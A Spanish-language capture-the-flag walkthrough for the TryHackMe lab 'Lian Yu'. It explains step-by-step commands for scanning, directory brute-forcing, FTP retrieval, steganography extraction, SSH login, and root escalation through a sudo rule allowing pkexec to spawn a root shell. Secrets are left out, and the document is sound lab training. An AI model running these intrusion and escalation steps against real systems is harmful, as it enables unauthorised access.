# Comandos explicados — LAB-021 Lian Yu

Ejecuta estos pasos únicamente contra la máquina de TryHackMe asignada. La IP puede cambiar al reiniciar el objetivo. Los tokens, contraseñas y banderas se omiten de este archivo.

## 1. Confirmar interfaz VPN y escanear

~~~bash
ip -br addr show tun0
nmap --top-ports 100 -sV -sC -oN nmap-top100.txt 10.64.186.136
~~~

`ip -br addr` muestra la interfaz VPN de TryHackMe. Nmap revisa los 100 puertos TCP más comunes, identifica servicios y versiones, ejecuta scripts predeterminados y guarda el registro local.

## 2. Inspeccionar el sitio y buscar rutas

~~~bash
curl -s -i http://10.64.186.136/
curl -s -i http://10.64.186.136/robots.txt
gobuster dir -u http://10.64.186.136 -w /usr/share/dirb/wordlists/big.txt -x php,txt,html -o gobuster-big.txt
curl -s -i http://10.64.186.136/island/
curl -s -i http://10.64.186.136/island/2100/
curl -s -i http://10.64.186.136/island/2100/green_arrow.ticket
~~~

`curl -i` muestra cabeceras y cuerpo. Gobuster prueba nombres de una lista; la lista `common.txt` usada dentro de `/island/` no encontró la ruta numérica. Cuando una lista pequeña no devuelve una ruta, amplía el diccionario y conserva claro qué rutas fueron descubiertas y cuáles se verificaron manualmente.

## 3. Decodificar Base58 sin guardar la respuesta en el archivo

Introduce el token en el prompt del script; no lo añadas al repositorio ni a un comando guardado en el historial:

~~~python
alphabet = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
token = input("Token Base58: ").strip()
number = 0
for char in token:
    number = number * 58 + alphabet.index(char)
decoded = number.to_bytes((number.bit_length() + 7) // 8, "big")
print(decoded.decode())
~~~

Base58 es una codificación. El algoritmo transforma cada carácter en un valor base 58 y reconstruye los bytes originales. En este token no había ceros iniciales representados por el carácter `1`.

## 4. Acceder a FTP y revisar archivos

~~~text
ftp 10.64.186.136
~~~

En el cliente FTP, usa el usuario indicado por la pista web y la contraseña recuperada localmente. La contraseña no se escribe en un comando. Dentro de `ftp>`:

~~~text
ls -la
get .other_user other_user.txt
mget *.png *.jpg
~~~

`ls -la` muestra también nombres ocultos. `get` y `mget` descargan archivos al directorio local actual. No publiques los originales ni las credenciales.

## 5. Reparar una copia del PNG

~~~bash
file Leave_me_alone.png
xxd -g 1 -l 32 Leave_me_alone.png
cp Leave_me_alone.png Leave_me_alone_fixed.png
~~~

El volcado mostró una firma distinta a la firma PNG estándar. Este script reemplaza solo los primeros ocho bytes de la copia:

~~~bash
python3 - <<'PY'
from pathlib import Path

p = Path("Leave_me_alone_fixed.png")
data = bytearray(p.read_bytes())
data[:8] = bytes.fromhex("89504e470d0a1a0a")
p.write_bytes(data)
PY
file Leave_me_alone_fixed.png
xdg-open Leave_me_alone_fixed.png
~~~

La imagen reparada aportó una frase de paso. Su valor no se copia aquí.

## 6. Extraer el ZIP oculto

~~~bash
steghide extract -sf aa.jpg
unzip -l ss.zip
unzip ss.zip
cat passwd.txt shado
~~~

`steghide` pedirá la frase de paso encontrada en la imagen reparada. El ZIP contiene archivos de pista; `shado` guarda la clave SSH, cuyo valor se mantiene privado.

## 7. SSH y escalada

~~~bash
ssh slade@10.64.186.136
id
cat ~/user.txt ~/.Important
sudo -l
sudo /usr/bin/pkexec /bin/bash
whoami
id
cat /root/root.txt
~~~

La contraseña SSH se obtiene localmente desde `shado`; no la guardes en la documentación. `sudo -l` muestra qué programas puede ejecutar el usuario como root. La regla de este objetivo permitía `/usr/bin/pkexec` y requería la contraseña de Slade. Verifica el resultado con `whoami` e `id`.
